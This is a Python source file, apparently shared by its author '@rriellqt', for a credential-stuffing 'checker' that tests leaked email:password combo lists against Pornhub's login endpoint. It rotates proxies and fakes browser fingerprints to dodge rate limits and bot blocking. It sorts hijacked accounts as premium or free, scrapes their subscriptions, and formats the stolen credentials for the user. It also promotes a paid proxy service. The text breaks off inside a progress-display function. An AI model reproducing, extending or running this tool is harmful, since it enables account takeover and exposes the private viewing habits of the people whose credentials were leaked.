import os
import re
import sys
import time
import random
import signal
import atexit
import threading
from collections import deque
from pathlib import Path
from concurrent.futures import ThreadPoolExecutor, wait, FIRST_COMPLETED, thread as futures

import requests as vanilla
try:
    from curl_cffi import requests
    swift = True
except ImportError:
    requests = vanilla
    swift = False

import urllib3
urllib3.disable_warnings(urllib3.exceptions.InsecureRequestWarning)

try:
    from rich import box
    from rich.align import Align
    from rich.console import Console
    from rich.live import Live
    from rich.panel import Panel
    from rich.table import Table
    from rich.text import Text
    from rich.padding import Padding
except ImportError as error:
    sys.exit(f"[!] Rich import failed: {error}")

for stream in (sys.stdout, sys.stderr):
    try:
        stream.reconfigure(encoding="utf-8", errors="backslashreplace")
    except Exception:
        pass

console = Console()

home = "https://www.pornhub.com"
login = "https://www.pornhub.com/login"
auth = "https://www.pornhub.com/front/authenticate"
subs = "https://www.pornhub.com/subscriptions"

profiles = [
    {"imp": "chrome131_android", "ua": "Mozilla/5.0 (Linux; Android 14; SM-S928B) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Mobile Safari/537.36"},
    {"imp": "chrome131_android", "ua": "Mozilla/5.0 (Linux; Android 14; Pixel 8 Pro) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Mobile Safari/537.36"},
    {"imp": "chrome131", "ua": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36"},
    {"imp": "chrome130", "ua": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/130.0.0.0 Safari/537.36"},
    {"imp": "chrome124", "ua": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/124.0.0.0 Safari/537.36"},
    {"imp": "chrome120", "ua": "Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.0.0 Safari/537.36"},
    {"imp": "chrome110", "ua": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/110.0.0.0 Safari/537.36"},
]

badkeys = (
    "incorrect password",
    "wrong password",
    "invalid password",
    "invalid username",
    "account not found",
    "user not found",
    "login failed",
)

pattern = re.compile(r"^[A-Za-z0-9._%+\-]+@[A-Za-z0-9.\-]+\.[A-Za-z]{2,}$")
pair = re.compile(
    r'"(?:email|username|login|user)"\s*:\s*"([^"\s@]+@[^"\s]+\.[^"\s]{2,})"'
    r'[^{}]{0,300}?"(?:password|passwd|pwd|pass)"\s*:\s*"([^"\n\r\t]{3,200})"',
    re.IGNORECASE,
)
entry = re.compile(
    r'(?:email|username|login|user)\s*[:=]\s*([a-zA-Z0-9._%+\-]+@[a-zA-Z0-9.\-]+\.[a-zA-Z]{2,})'
    r'[^\n]{0,80}?(?:password|passwd|pwd|pass)\s*[:=]\s*([^\s,;|]{3,200})',
    re.IGNORECASE,
)
token = re.compile(r'([a-zA-Z0-9._%+\-]+@[a-zA-Z0-9.\-]+\.[a-zA-Z]{2,}):([^\s|,;>"\']+)')
blacklist = frozenset({"*none*", "none", "null", "undefined", "n/a", "na", "unknown", "empty", "password"})

author = "ᴄʜᴇᴄᴋᴇʀ ʙʏ @rriellqt | ʀɪᴇʟ"
admin = ""
tries = 4
delay = 0.5
slack = 1.3
limit = 25.0
hands = 25

green = "bright_green"
lime = "green"
red = "bright_red"
yellow = "yellow"
cyan = "cyan"
magenta = "magenta"
purple = "medium_purple1"
gray = "dim"
white = "white"
reset = ""

mutex = threading.Lock()
canvas = threading.Lock()
halt = threading.Event()
running = False
exited = False

data = {
    "total": 0,
    "done": 0,
    "hit": 0,
    "free": 0,
    "bad": 0,
    "skip": 0,
    "start": 0.0,
    "status": "ACTIVE",
    "feed": deque(maxlen=14),
}

def farewell():
    global exited
    if exited:
        return
    exited = True
    width = min(84, max(64, console.width - 4))
    inner = width - 4
    header = Table.grid(expand=True)
    header.add_column(justify="left", no_wrap=True)
    header.add_column(justify="right", no_wrap=True)
    header.add_row(
        "[bold yellow]◆  ᴘᴏʀɴʜᴜʙ ᴄʜᴇᴄᴋᴇʀ[/bold yellow]  [dim]•[/dim]  [white]ꜱᴇꜱꜱɪᴏɴ ᴛᴇʀᴍɪɴᴀᴛᴇᴅ[/white]",
        "[dim][[/dim] [yellow]ᴇxɪᴛ[/yellow] [dim]][/dim]",
    )
    logo = [
        r"██████╗ ██╗   ██╗███████╗",
        r"██╔══██╗╚██╗ ██╔╝██╔════╝",
        r"██████╔╝ ╚████╔╝ █████╗  ",
        r"██╔══██╗  ╚██╔╝  ██╔══╝  ",
        r"██████╔╝   ██║   ███████╗",
        r"╚═════╝    ╚═╝   ╚══════╝",
    ]
    left = [
        "  ╭──●────┐   ",
        "╭─┼──●──╮ │   ",
        "│ ╰─────╯ │   ",
        "╰─┼──●──╯ │   ",
        "  ╰──●────┘   ",
        "              ",
    ]
    right = [
        "   ┌────●──╮  ",
        "   │ ╭──●──┼─╮",
        "   │ ╰─────╯ │",
        "   │ ╰──●──┼─╯",
        "   └────●──╯  ",
        "              ",
    ]
    art = Table.grid(padding=(0, 0), expand=False)
    art.add_column(width=14, no_wrap=True)
    art.add_column(width=25, no_wrap=True)
    art.add_column(width=14, no_wrap=True)
    for index, row in enumerate(logo):
        if index < 2:
            tone = "bold bright_yellow"
        elif index < 4:
            tone = "bold yellow"
        elif index == 4:
            tone = "yellow"
        else:
            tone = "dim yellow"
        art.add_row(
            Text(left[index], style="dim yellow"),
            Text(row, style=tone),
            Text(right[index], style="dim yellow"),
        )
    message = Text.from_markup("[white]ᴛʜᴀɴᴋ ʏᴏᴜ ꜰᴏʀ ᴜꜱɪɴɢ ᴘᴏʀɴʜᴜʙ ᴄʜᴇᴄᴋᴇʀ[/white]  [dim]·[/dim]  [yellow]ꜱᴇᴇ ʏᴏᴜ ɴᴇxᴛ ᴛɪᴍᴇ[/yellow]")
    divider = "[dim]" + ("─" * inner) + "[/dim]"
    shell = Table.grid(padding=(0, 0), expand=True)
    shell.add_column(ratio=1)
    shell.add_row(header)
    shell.add_row(divider)
    shell.add_row(Padding(Align.center(art), (1, 0, 0, 0)))
    shell.add_row(Padding(Align.center(message), (1, 0, 1, 0)))
    shell.add_row(divider)
    shell.add_row(Align.center(Text.from_markup(f"[magenta]{author}[/magenta]")))
    console.print()
    console.print(Align.center(Panel(shell, border_style="yellow", box=box.ROUNDED, width=width, padding=(0, 1))))
    console.print()

def abort(code, frame):
    if not running or halt.is_set():
        console.print()
        farewell()
        sys.stdout.flush()
        sys.stderr.flush()
        os._exit(0)
    halt.set()

def wipe():
    os.system("cls" if os.name == "nt" else "clear")

def crest():
    wipe()
    logo = [
        r"██████╗  ██████╗ ██████╗ ███╗   ██╗██╗  ██╗██╗   ██╗██████╗ ",
        r"██╔══██╗██╔═══██╗██╔══██╗████╗  ██║██║  ██║██║   ██║██╔══██╗",
        r"██████╔╝██║   ██║██████╔╝██╔██╗ ██║███████║██║   ██║██████╔╝",
        r"██╔═══╝ ██║   ██║██╔══██╗██║╚██╗██║██╔══██║██║   ██║██╔══██╗",
        r"██║     ╚██████╔╝██║  ██║██║ ╚████║██║  ██║╚██████╔╝██████╔╝",
        r"╚═╝      ╚═════╝ ╚═╝  ╚═╝╚═╝  ╚═══╝╚═╝  ╚═╝ ╚═════╝ ╚═════╝ ",
        r"░░        ░░░░░░  ░░   ░░ ░░░    ░░ ░░   ░░  ░░░░░░  ░░░░░░ ",
    ]
    grid = Table.grid(padding=(0, 0), expand=False)
    grid.add_column(width=60, no_wrap=True)
    for index, row in enumerate(logo):
        if index < 2:
            tone = "bold bright_yellow"
        elif index < 5:
            tone = "bold yellow"
        elif index == 5:
            tone = "yellow"
        else:
            tone = "dim yellow"
        grid.add_row(Text(row, style=tone))
    console.print()
    console.print(Align.center(grid))
    console.print()

def inquire(title, hint, default=None):
    console.print()
    width = min(84, max(64, console.width - 4))
    margin = max(0, (console.width - width) // 2)
    text = Text()
    text.append(f"{title}  ", style="bold bright_white")
    text.append(f"{hint}", style="dim")
    if default is not None:
        text.append("\nDefault: ", style="dim")
        text.append(f"{default}", style="bold yellow")
    panel = Panel(text, border_style="yellow", box=box.ROUNDED, expand=False, padding=(0, 2))
    console.print(Padding(panel, (0, 0, 0, margin)))
    console.print()
    try:
        value = console.input(" " * margin + "[bold yellow]❯[/bold yellow] ").strip()
    except (EOFError, KeyboardInterrupt):
        console.print()
        farewell()
        sys.stdout.flush()
        sys.stderr.flush()
        os._exit(0)
    return value if value else default

def select():
    width = min(84, max(64, console.width - 4))
    inner = width - 4
    folder = Path("Combo")
    if folder.exists() and folder.is_dir():
        files = list(folder.glob("*.txt"))
    else:
        files = list(Path(".").glob("*.txt"))
    excluded = ("hits.txt", "free.txt", "unchecked.txt", "proxies.txt")
    files = [item for item in files if item.name not in excluded]
    if not files:
        console.print(f"[{red}]No .txt files found in Combo or current directory.[/{red}]")
        farewell()
        sys.stdout.flush()
        sys.stderr.flush()
        os._exit(1)
    records = []
    for item in sorted(files, key=lambda file: file.name.lower()):
        size = item.stat().st_size
        estimate = max(1, size // 32) if size > 0 else 0
        location = f"{item.parent.name}/" if item.parent.name else "./"
        records.append((item, item.name, location, size, estimate))
    header = Table.grid(expand=True)
    header.add_column(justify="left")
    header.add_column(justify="right")
    header.add_row(
        "[bold yellow]◆  ᴄᴏᴍʙᴏ ᴠᴀᴜʟᴛ[/bold yellow]  [dim]•[/dim]  [white]ꜱᴇʟᴇᴄᴛ ᴘᴀʏʟᴏᴀᴅ[/white]",
        f"[dim][[/dim] [yellow]{len(records)} ꜰɪʟᴇꜱ[/yellow] [dim]][/dim]",
    )
    ledger = Table(
        show_header=True,
        box=box.SIMPLE_HEAD,
        border_style="dim",
        header_style="bold yellow",
        padding=(0, 1),
        expand=True,
    )
    ledger.add_column("#", width=5, no_wrap=True)
    ledger.add_column("ꜰɪʟᴇ ɴᴀᴍᴇ", ratio=1, no_wrap=True)
    ledger.add_column("ʟᴏᴄᴀᴛɪᴏɴ", width=11, no_wrap=True)
    ledger.add_column("ᴇꜱᴛ. ʟɪɴᴇꜱ", width=11, justify="right", no_wrap=True)
    ledger.add_column("ꜱɪᴢᴇ", width=10, justify="right", no_wrap=True)
    for index, (_, name, location, size, estimate) in enumerate(records):
        badge = f"[yellow]{index + 1:02d}[/yellow]"
        cap = max(12, inner - 40)
        shown = name if len(name) <= cap else name[: cap - 3] + "..."
        ledger.add_row(badge, f"[white]{shown}[/white]", f"[dim]{location}[/dim]", f"[white]~{estimate:,}[/white]", f"[bright_white]{size} B[/bright_white]")
    divider = "[dim]" + ("─" * inner) + "[/dim]"
    shell = Table.grid(padding=(0, 0), expand=True)
    shell.add_column(ratio=1)
    shell.add_row(header)
    shell.add_row(divider)
    shell.add_row(ledger)
    console.print(Align.center(Panel(shell, border_style="yellow", box=box.ROUNDED, width=width, padding=(0, 1))))
    console.print()
    margin = max(0, (console.width - width) // 2)
    while True:
        try:
            raw = console.input(" " * margin + "[bold yellow]❯ ᴛᴀʀɢᴇᴛ ❯ [/bold yellow]").strip().lower()
        except (KeyboardInterrupt, EOFError):
            console.print()
            farewell()
            sys.stdout.flush()
            sys.stderr.flush()
            os._exit(0)
        if not raw:
            continue
        try:
            choice = int(raw)
            if 1 <= choice <= len(records):
                return records[choice - 1][0]
        except ValueError:
            pass
        console.print(" " * margin + "[bold red]✖ Invalid selection.[/bold red]")

def notice():
    width = min(84, max(64, console.width - 4))
    inner = width - 4
    header = Table.grid(expand=True)
    header.add_column(justify="left", no_wrap=True)
    header.add_column(justify="right", no_wrap=True)
    header.add_row(
        "[bold yellow]⚠  ᴀᴅᴍɪɴ ᴘʀᴏxʏ ᴜɴᴀᴠᴀɪʟᴀʙʟᴇ[/bold yellow]  [dim]•[/dim]  [white]ᴏᴡɴᴇʀ ɴᴏᴛɪᴄᴇ[/white]",
        "[dim][[/dim] [yellow]ʀᴇᴍᴏᴠᴇᴅ[/yellow] [dim]][/dim]",
    )
    body = Table.grid(padding=(0, 1), expand=True)
    body.add_column(ratio=1, no_wrap=True)
    body.add_row("[bold bright_white]ᴀᴅᴍɪɴ ᴘʀᴏxʏ ʀᴇᴍᴏᴠᴇᴅ ʙʏ ᴏᴡɴᴇʀ ʙᴇꜰᴏʀᴇ ᴛʀᴀɴꜱꜰᴇʀ.[/bold bright_white]")
    body.add_row("")
    body.add_row("[bold yellow]✦ ꜱᴘᴇᴄꜱ[/bold yellow]")
    body.add_row("  [yellow]▸[/yellow] [white]ᴀᴜᴛᴏ-ʀᴏᴛᴀᴛɪɴɢ ɪᴘ ᴘᴏᴏʟ · ᴜɴʟɪᴍɪᴛᴇᴅ ʙᴀɴᴅᴡɪᴅᴛʜ[/white]")
    body.add_row("  [yellow]▸[/yellow] [white]ʜɪɢʜ-ᴛʜʀᴇᴀᴅ ʀᴇᴀᴅʏ (200+) · ɴᴏ ꜱᴄʀᴀᴘɪɴɢ[/white]")
    body.add_row("")
    body.add_row("[bold yellow]✦ ᴄᴏᴍᴘᴀᴛɪʙɪʟɪᴛʏ[/bold yellow]")
    body.add_row("  [yellow]▸[/yellow] [white]ᴡᴏʀᴋꜱ ᴏɴ ᴛʜɪꜱ ᴛᴏᴏʟ & ʏᴏᴜʀ ᴏᴛʜᴇʀ ᴘʀᴏᴊᴇᴄᴛꜱ[/white]")
    body.add_row("  [yellow]▸[/yellow] [white]ꜱᴛᴀɴᴅᴀʀᴅ ʜᴛᴛᴘ ᴀᴜᴛʜ · ᴛᴇʀᴍᴜx, ᴘᴄ & ᴠᴘꜱ[/white]")
    body.add_row("")
    body.add_row("[bold yellow]✦ ᴀᴠᴀɪʟ ᴀᴄᴄᴇꜱꜱ[/bold yellow]")
    body.add_row("  [yellow]▸[/yellow] [white]ᴘʀɪᴄᴇ :[/white] [bold bright_yellow]400 ᴘʜᴘ[/bold bright_yellow]  [dim]·[/dim]  [white]ᴅᴍ :[/white] [bold bright_yellow]@rriellqt[/bold bright_yellow]")
    body.add_row("")
    body.add_row("[dim yellow]ᴄʜᴏᴏꜱᴇ [02] ᴘʀᴏxʏ ꜰɪʟᴇ ᴏʀ [03] ᴅɪʀᴇᴄᴛ / ᴠᴘɴ ᴛᴏ ᴄᴏɴᴛɪɴᴜᴇ.[/dim yellow]")
    divider = "[dim]" + ("─" * inner) + "[/dim]"
    shell = Table.grid(padding=(0, 0), expand=True)
    shell.add_column(ratio=1)
    shell.add_row(header)
    shell.add_row(divider)
    shell.add_row(Padding(body, (1, 0)))
    console.print()
    console.print(Align.center(Panel(shell, border_style="yellow", box=box.ROUNDED, width=width, padding=(0, 1))))
    console.print()

def route():
    width = min(84, max(64, console.width - 4))
    inner = width - 4
    configured = bool(admin and admin.strip())
    source = "built-in relay" if configured else "removed by owner"
    badge = "ᴅᴇꜰᴀᴜʟᴛ" if configured else "ᴜɴᴀᴠᴀɪʟᴀʙʟᴇ"
    present = os.path.exists("proxies.txt") and os.path.getsize("proxies.txt") > 0
    hint = "proxies.txt" if present else "custom path"
    options = [
        ("01", "ᴀᴅᴍɪɴ ᴘʀᴏxʏ", source, badge),
        ("02", "ᴘʀᴏxʏ ꜰɪʟᴇ", hint, "ᴘᴏᴏʟ"),
        ("03", "ᴅɪʀᴇᴄᴛ / ᴠᴘɴ", "no proxy", "ʟᴏᴄᴀʟ"),
    ]
    header = Table.grid(expand=True)
    header.add_column(justify="left")
    header.add_column(justify="right")
    header.add_row(
        "[bold yellow]◆  ᴘʀᴏxʏ ʀᴏᴜᴛɪɴɢ[/bold yellow]  [dim]•[/dim]  [white]ꜱᴇʟᴇᴄᴛ ᴛʀᴀɴꜱᴘᴏʀᴛ[/white]",
        "[dim][[/dim] [yellow]3 ᴍᴏᴅᴇꜱ[/yellow] [dim]][/dim]",
    )
    ledger = Table(
        show_header=True,
        box=box.SIMPLE_HEAD,
        border_style="dim",
        header_style="bold yellow",
        padding=(0, 1),
        expand=True,
    )
    ledger.add_column("#", width=5, no_wrap=True)
    ledger.add_column("ʀᴏᴜᴛᴇ", ratio=1, no_wrap=True)
    ledger.add_column("ꜱᴏᴜʀᴄᴇ", width=18, no_wrap=True)
    ledger.add_column("ᴛʏᴘᴇ", width=12, justify="right", no_wrap=True)
    for number, label, location, tag in options:
        tone = "bright_yellow" if (number != "01" or configured) else "dim"
        ledger.add_row(
            f"[yellow]{number}[/yellow]",
            f"[white]{label}[/white]",
            f"[dim]{location}[/dim]",
            f"[{tone}]{tag}[/{tone}]",
        )
    divider = "[dim]" + ("─" * inner) + "[/dim]"
    shell = Table.grid(padding=(0, 0), expand=True)
    shell.add_column(ratio=1)
    shell.add_row(header)
    shell.add_row(divider)
    shell.add_row(ledger)
    console.print(Align.center(Panel(shell, border_style="yellow", box=box.ROUNDED, width=width, padding=(0, 1))))
    console.print()
    margin = max(0, (console.width - width) // 2)
    while True:
        try:
            raw = console.input(" " * margin + "[bold yellow]❯ ʀᴏᴜᴛᴇ ❯ [/bold yellow]").strip()
        except (KeyboardInterrupt, EOFError):
            console.print()
            farewell()
            sys.stdout.flush()
            sys.stderr.flush()
            os._exit(0)
        if not raw or raw in ("1", "01"):
            if not configured:
                notice()
                continue
            return [admin.strip()]
        if raw in ("2", "02"):
            path = "proxies.txt" if present else inquire("Proxy File", "enter path to .txt", "proxies.txt")
            proxies, _ = ingest(path)
            if not proxies:
                console.print(" " * margin + "[bold red]✖ No valid proxies loaded — falling back to Direct.[/bold red]")
                return []
            return proxies
        if raw in ("3", "03"):
            return []
        console.print(" " * margin + "[bold red]✖ Invalid route selection.[/bold red]")

def scrub(raw):
    if not raw:
        return None
    raw = raw.strip()
    if not raw or raw.startswith("#"):
        return None
    if "://" in raw:
        return raw
    if "@" in raw:
        head, tail = raw.split("@", 1)
        left, right = head.split(":"), tail.split(":")
        if len(left) == 2 and left[1].isdigit() and len(right) == 2:
            return f"http://{right[0]}:{right[1]}@{left[0]}:{left[1]}"
        return f"http://{raw}"
    parts = raw.split(":")
    if len(parts) == 2 and parts[1].isdigit():
        return f"http://{parts[0]}:{parts[1]}"
    if len(parts) == 4:
        if parts[1].isdigit() and 1 <= int(parts[1]) <= 65535:
            return f"http://{parts[2]}:{parts[3]}@{parts[0]}:{parts[1]}"
        if parts[3].isdigit() and 1 <= int(parts[3]) <= 65535:
            return f"http://{parts[0]}:{parts[1]}@{parts[2]}:{parts[3]}"
    return None

def ingest(path):
    valid, invalid = [], 0
    if not path or not os.path.exists(path):
        return valid, invalid
    with open(path, "r", encoding="utf-8", errors="ignore") as handle:
        for line in handle:
            proxy = scrub(line)
            if proxy:
                valid.append(proxy)
            elif line.strip() and not line.strip().startswith("#"):
                invalid += 1
    return list(dict.fromkeys(valid)), invalid

class lender:
    def __init__(self, proxies):
        self.proxies = list(proxies)
        self.bad = set()
        self.cooled = {}
        self.index = 0
        self.lock = threading.Lock()

    def next(self, exclude=None):
        if not self.proxies:
            return None
        now = time.time()
        with self.lock:
            available = [item for item in self.proxies if item not in self.bad and self.cooled.get(item, 0.0) <= now]
            if not available:
                self.bad.clear()
                self.cooled.clear()
                available = list(self.proxies)
            if exclude and len(available) > 1:
                filtered = [item for item in available if item != exclude]
                if filtered:
                    available = filtered
            chosen = available[self.index % len(available)]
            self.index += 1
        return {"http": chosen, "https": chosen}

    def discard(self, proxy):
        if not proxy or len(self.proxies) <= 1:
            return
        address = proxy.get("http") if isinstance(proxy, dict) else proxy
        if not address:
            return
        with self.lock:
            self.bad.add(address)

    def chill(self, proxy, seconds=90.0):
        if not proxy:
            return
        address = proxy.get("http") if isinstance(proxy, dict) else proxy
        if not address:
            return
        with self.lock:
            self.cooled[address] = time.time() + seconds

def clean(password):
    if not password:
        return ""
    password = str(password).strip()
    if not password:
        return ""
    if any(char in password for char in ("\n", "\r", "\t", " ")):
        return ""
    password = password.rstrip(',;"\')]}')
    if len(password) < 1 or len(password) > 200:
        return ""
    if password.startswith(("http://", "https://")):
        return ""
    if password.lower() in blacklist:
        return ""
    return password

def valid(email):
    if not email or "@" not in email:
        return False
    local, _, domain = email.partition("@")
    if not local or not domain or "." not in domain:
        return False
    if any(char in email for char in ("\n", "\r", "\t", " ", "\x00")):
        return False
    return bool(pattern.match(email))

def extract(content):
    items = []
    seen = set()
    for match in pair.finditer(content):
        email = match.group(1).lower()
        password = clean(match.group(2))
        tag = f"{email}:{password}"
        if password and valid(email) and tag not in seen:
            seen.add(tag)
            items.append(tag)
    for match in entry.finditer(content):
        email = match.group(1).lower()
        password = clean(match.group(2))
        tag = f"{email}:{password}"
        if password and valid(email) and tag not in seen:
            seen.add(tag)
            items.append(tag)
    for raw in content.splitlines():
        line = raw.strip()
        if not line or line.startswith("#"):
            continue
        if ":" in line and "://" not in line[:10]:
            head, _, tail = line.partition(":")
            head = head.strip()
            if "@" in head and "@" not in tail and valid(head):
                password = tail.strip()
                for sep in (" | ", "||", "\t|", ";", ","):
                    if sep in password:
                        password = password.split(sep)[0].strip()
                password = clean(password)
                tag = f"{head.lower()}:{password}"
                if password:
                    if tag not in seen:
                        seen.add(tag)
                        items.append(tag)
                    continue
        for match in token.finditer(line):
            email = match.group(1).lower()
            password = clean(match.group(2))
            tag = f"{email}:{password}"
            if password and valid(email) and tag not in seen:
                seen.add(tag)
                items.append(tag)
    return items

def session(proxy=None, profile=None, timeout=25.0):
    chosen = profile or random.choice(profiles)
    if swift:
        instance = None
        for attempt in (chosen["imp"], "chrome131", "chrome124", "chrome120", None):
            if attempt is None:
                try:
                    instance = requests.Session(timeout=timeout)
                    break
                except Exception:
                    instance = requests.Session()
                    break
            try:
                instance = requests.Session(impersonate=attempt, timeout=timeout)
                break
            except Exception:
                continue
        if instance is None:
            instance = requests.Session()
    else:
        instance = vanilla.Session()
    try:
        instance.verify = False
    except Exception:
        pass
    if proxy:
        instance.proxies = {"http": proxy["http"], "https": proxy["https"]}
    try:
        instance.cookies.clear()
    except Exception:
        pass
    return instance

def badcreds(message):
    if not message:
        return False
    lower = message.lower()
    return any(key in lower for key in badkeys)

def secret(transport, ua, timeout):
    headers = {
        "accept": "text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8",
        "accept-language": "en-US,en;q=0.9",
        "user-agent": ua,
    }
    try:
        response = transport.get(login, headers=headers, timeout=timeout)
    except Exception:
        return "PROXY", {}

    if response.status_code == 429:
        return "RATE", {}
    if response.status_code in (403, 451):
        return "CF", {}
    if response.status_code != 200:
        return "CHILL", {"error": f"http_{response.status_code}"}

    text = response.text or ""
    match = re.search(r'name=["\']token["\']\s+value=["\']([^"\']+)["\']', text)
    if not match:
        match = re.search(r'value=["\']([^"\']+)["\']\s+name=["\']token["\']', text)
    if not match:
        return "CHILL", {"error": "token_missing"}
    return "OK", {"csrf": match.group(1)}

def signin(transport, email, password, csrf, ua, timeout):
    payload = {
        "email": email,
        "password": password,
        "token": csrf,
        "from": "pc_login_modal_:index",
    }
    headers = {
        "accept": "application/json, text/plain, */*",
        "accept-language": "en-US,en;q=0.9",
        "content-type": "application/x-www-form-urlencoded",
        "origin": home,
        "referer": login,
        "user-agent": ua,
        "x-requested-with": "XMLHttpRequest",
    }
    try:
        response = transport.post(auth, data=payload, headers=headers, timeout=timeout)
    except Exception:
        return "PROXY", {}

    if response.status_code == 429:
        return "RATE", {}
    if response.status_code in (403, 451):
        return "CF", {}
    if response.status_code != 200:
        return "CHILL", {"error": f"http_{response.status_code}"}

    try:
        parsed = response.json()
    except Exception:
        return "CHILL", {"error": "parse"}

    if str(parsed.get("success")) != "1":
        message = str(parsed.get("message") or "Auth failed")
        if badcreds(message):
            return "BAD", {"reason": message}
        return "CHILL", {"error": message}

    username = parsed.get("username") or ""
    premium = str(parsed.get("premium_redirect_cookie")) == "1"
    return "OK", {"username": username, "premium": premium}

def inspect(transport, ua, timeout):
    counts = {"models": 0, "channels": 0, "pornstars": 0}
    subscribed = False
    names = []
    headers = {
        "accept": "text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8",
        "accept-language": "en-US,en;q=0.9",
        "referer": home,
        "user-agent": ua,
    }
    try:
        response = transport.get(subs, headers=headers, timeout=timeout)
    except Exception:
        return {"counts": counts, "subscribed": subscribed, "names": names, "total": 0}

    if response.status_code != 200:
        return {"counts": counts, "subscribed": subscribed, "names": names, "total": 0}

    html = response.text or ""
    logged = re.search(r'var\s+isLoggedIn\s*=\s*"(\d)"', html)
    if not logged or logged.group(1) != "1":
        return {"counts": counts, "subscribed": subscribed, "names": names, "total": 0}

    for category in ("models", "channels", "pornstars"):
        match = re.search(rf'data-type="{category}"\s+data-count="(\d+)"', html)
        if match:
            counts[category] = int(match.group(1))

    if sum(counts.values()) == 0:
        fallbacks = (
            (r"Models\s*\((\d+)\)", "models"),
            (r"Channels\s*\((\d+)\)", "channels"),
            (r"Pornstars\s*\((\d+)\)", "pornstars"),
        )
        for regex, category in fallbacks:
            match = re.search(regex, html, re.IGNORECASE)
            if match:
                counts[category] = int(match.group(1))

    subscribed = not ("no subscriptions yet" in html.lower() or "no subscriptions" in html.lower())
    links = re.findall(r'<a[^>]*href="/(model|channel|pornstar)/[^"]+"[^>]*>([^<]+)</a>', html)
    for kind, title in links[:10]:
        names.append(f"{kind}:{title.strip()}")

    return {
        "counts": counts,
        "subscribed": subscribed,
        "names": names,
        "total": sum(counts.values()),
    }

def verify(email, password, proxy, timeout):
    chosen = random.choice(profiles)
    ua = chosen["ua"]
    transport = session(proxy=proxy, profile=chosen, timeout=timeout)
    try:
        status, grant = secret(transport, ua, timeout)
        if status != "OK":
            return status, grant

        status, grant = signin(transport, email, password, grant["csrf"], ua, timeout)
        if status != "OK":
            return status, grant

        info = inspect(transport, ua, timeout)
        info["email"] = email
        info["password"] = password
        info["username"] = grant["username"]
        info["premium"] = grant["premium"]
        kind = "HIT" if grant["premium"] else "FREE"
        return kind, info
    except Exception:
        return "PROXY", {}
    finally:
        try:
            transport.close()
        except Exception:
            pass

def audit(pool, combo, timeout):
    email, _, password = combo.partition(":")
    password = password.partition("|")[0].strip()
    target = email.strip().lower()
    if not valid(target) or not password:
        return combo, "BAD", {"reason": "malformed_combo"}
    previous = None
    for _ in range(tries):
        if halt.is_set():
            break
        proxy = pool.next(exclude=previous)
        previous = proxy
        state, info = verify(target, password, proxy, timeout)
        if state in ("HIT", "FREE", "BAD"):
            return combo, state, info
        if state == "CF" and proxy:
            pool.chill(proxy, 180.0)
        elif state == "RATE" and proxy:
            pool.chill(proxy, 90.0)
        elif state == "PROXY" and proxy:
            pool.discard(proxy)
        elif state == "CHILL" and proxy:
            pool.chill(proxy, 30.0)
        if halt.wait(random.uniform(delay, slack)):
            break
    return combo, "SKIP", {}

def plate(combo, kind, info):
    email, _, password = combo.partition(":")
    tags = {
        "HIT": "ᴘʀᴇᴍɪᴜᴍ · ꜱᴜʙꜱᴄʀɪʙᴇᴅ",
        "FREE": "ꜰʀᴇᴇ ᴀᴄᴄᴏᴜɴᴛ",
    }
    tag = tags.get(kind, kind.lower())
    rule = "=" * 60
    lines = [
        rule,
        f"● PORNHUB · {tag}",
        f"│ {email}",
        f"│ {password}",
    ]

    details = []
    if info.get("username"):
        details.append(f"│ username: {info['username']}")
    details.append(f"│ plan: {'Premium' if info.get('premium') else 'Free'}")
    if details:
        lines.extend(["│", "○ ACCOUNT", *details])

    counts = info.get("counts") or {}
    breakdown = f"models={counts.get('models', 0)} · channels={counts.get('channels', 0)} · pornstars={counts.get('pornstars', 0)}"
    quota = [
        f"│ subscriptions: {info.get('total', 0)}",
        f"│ breakdown: {breakdown}",
        f"│ has subs: {'yes' if info.get('subscribed') else 'no'}",
    ]
    names = info.get("names") or []
    if names:
        quota.append(f"│ followed: {', '.join(names[:5])}")
    lines.extend(["│", "○ SUBSCRIPTIONS", *quota])

    lines.extend(["│", f"● {author}", rule])
    return "\n".join(lines)

def gauge():
    width = max(72, console.width - 2)
    inner = width - 4
    now = time.time()
    elapsed = max(now - data["start"], 0.001) if data["start"] > 0 else 0.001
    pace = data["done"] / elapsed
    percent = (data["done"] / data["total"]) * 100 if data["total"] else 0.0
    remaining = max(data["total"] - data["done"], 0)
    eta = (remaining / pace) if pace > 0 and remaining > 0 else 0.0
    countdown = f"{int(eta // 60):02d}m {int(eta % 60):02d}s" if remaining > 0 else ("00m 00s" if data["done"] else "--")
    clock = f"{int(elapsed // 60):02d}:{int(elapsed % 60):02d}"
    tone = "bold bright_green" if data["status"] == "COMPLETE" else ("bold yellow" if data["status"] == "INTERRUPTED" else "bold green")
    header = Table.grid(expand=True)
    header.add_column(justify="left", no_wrap=True)
    header.add_column(justify="right", no_wrap=True)
    header.add_row(
        "[bold yellow]◆  PORNHUB CHECKER[/bold yellow]  [dim]•[/dim]  [white]@rriellqt | riel[/white]",
        f"[white]{pace:.1f}/s[/white]  [dim]•[/dim]  [white]◷ {clock}[/white]  [dim]•[/dim]  [{tone}]● {data['status']}[/{tone}]",
    )
    span = max(24, inner - 34)
    filled = int(min(100.0, max(0.0, percent)) / 100.0 * span)
    bar = f"[yellow]{'▰' * filled}[/yellow][dim]{'▱' * (span - filled)}[/dim]"
    meter = Table.grid(expand=True)
    meter.add_column(justify="left", no_wrap=True)
    meter.add_column(justify="center", no_wrap=True)
    meter.add_column(justify="right", no_wrap=True)
    meter.add_row(
        f"[bold yellow]PROGRESS[/bold yellow]  [dim][[/dim] [bright_white]{percent:5.1f}%[/bright_white] [dim]][/dim]  [white]{data['done']:,} / {data['total']:,}[/white]",
        f"[dim]ETA[/dim] [yellow]▸[/yellow] [white]{countdown}[/white]",
